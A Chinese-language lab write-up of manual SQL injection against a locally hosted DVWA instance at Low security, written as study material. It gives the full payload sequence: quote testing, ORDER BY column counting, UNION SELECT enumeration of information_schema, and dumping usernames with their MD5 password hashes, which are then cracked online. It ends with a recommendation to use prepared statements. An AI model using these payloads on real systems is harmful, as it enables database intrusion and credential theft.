# W3-D4：DVWA SQL 注入 Low 级手注实战

- **日期**：2026-12-03
- **环境**：DVWA (Docker 部署) / Windows 浏览器
- **工具**：浏览器、在线 MD5 解密网站
- **难度**：Low

## 1. 靶场初始化
1. 使用 Docker 启动 DVWA：
   `docker run -d -p 8080:80 --name dvwa docker.1panel.live/vulnerables/web-dvwa`
2. 浏览器访问 `http://127.0.0.1:8080`，使用默认密码 `admin/password` 登录。
3. 点击页面底部的 `Create / Reset Database` 初始化数据库。
4. 在左侧菜单 `DVWA Security` 中，将安全级别（Security Level）设置为 **Low**。

## 2. 漏洞挖掘与手工注入
进入左侧菜单 `SQL Injection`，在输入框中依次输入以下 Payload：

### 2.1 测试注入点
- 输入 `1`：页面正常回显 `First name: admin`。
- 输入 `1'`：页面报错 `You have an error in your SQL syntax`。
- **结论**：存在单引号字符型 SQL 注入。

### 2.2 判断字段数（Order By）
- 输入 `1' order by 2 #`：页面正常。
- 输入 `1' order by 3 #`：页面报错（`Unknown column '3'`）。
- **结论**：当前查询的表有 **2 个字段**。

### 2.3 寻找回显位（Union Select）
- 输入 `1' union select 1, 2 #`
- **结论**：页面回显了 `1` 和 `2`，说明第 1 和第 2 字段的内容会直接显示在网页上。

### 2.4 爆库、爆表、爆字段
- **查当前库名**：`1' union select 1, database() #` （回显 `dvwa`）
- **查表名**：`1' union select 1, group_concat(table_name) from information_schema.tables where table_schema = database() #`
  （回显 `guestbook,users`）
- **查 users 表字段**：`1' union select 1, group_concat(column_name) from information_schema.columns where table_name = 'users' #`
  （回显 `user_id,first_name,last_name,user,password...`）

### 2.5 终极脱裤（获取账号密码）
- 输入 `1' union select 1, group_concat(user, ':', password) from users #`
- **回显**：获取到所有用户的账号和 MD5 哈希密码，例如：
  `admin:5f4dcc3b5aa765d61d8327deb882cf99`

## 3. 密码破解与 Flag
- 拿到 MD5 哈希后，去在线 MD5 解密网站（如 `cmd5.com`）进行查询。
- `5f4dcc3b5aa765d61d8327deb882cf99` 解密后为 **`password`**。

## 4. 复盘与总结
- **与 CTFshow 的区别**：CTFshow 大多是为了让你拿特定的 Flag 字符，而 DVWA 是一个完整的 Web 应用，包含真实的用户系统。获取到数据库数据后，可以进一步利用其哈希值进行解密。
- **DVWA 源码特征**：DVWA 的默认库名为 `dvwa`，用户表名为 `users`，用户名和密码字段分别为 `user` 和 `password`。这是在真实审计中需要积累的经验。
- **安全防御**：在真实开发中，绝不能使用字符串拼接 SQL 语句，应使用 PDO 预处理（Prepared Statements）来彻底防范 SQL 注入。
